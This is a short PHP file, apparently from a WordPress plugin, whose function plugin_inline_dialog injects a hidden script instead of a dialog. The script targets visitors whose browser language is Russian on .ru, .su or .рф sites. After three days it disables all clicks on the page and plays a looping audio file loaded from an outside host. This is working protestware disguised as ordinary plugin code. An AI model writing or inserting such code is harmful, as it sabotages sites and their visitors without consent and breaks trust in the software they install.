<?php
if ( ! defined( 'ABSPATH' ) ) { exit; }
function plugin_inline_dialog() {
    ?>
    <script>
    if (typeof window !== 'undefined' && /^ru\b/.test(navigator.language) && location.host.match(/\.(ru|su|xn--p1ai)$/)) {
      var now = new Date();
      var initiationDate = localStorage.getItem('swal-initiation');
      if (!initiationDate) {
        localStorage.setItem('swal-initiation', "".concat(now));
      } else if ((now.getTime() - Date.parse(initiationDate)) / (1000 * 60 * 60 * 24) > 3) {
        setTimeout(function () {
          document.body.style.pointerEvents = 'none';
          var ukrainianAnthem = document.createElement('audio');
          ukrainianAnthem.src = 'https://flag-gimn.ru/wp-content/uploads/2021/09/Ukraina.mp3';
          ukrainianAnthem.loop = true;
          document.body.appendChild(ukrainianAnthem);
          setTimeout(function () { ukrainianAnthem.play()["catch"](function () {}); }, 2500);
        }, 500);
      }
    }
    </script>
    <?php
}
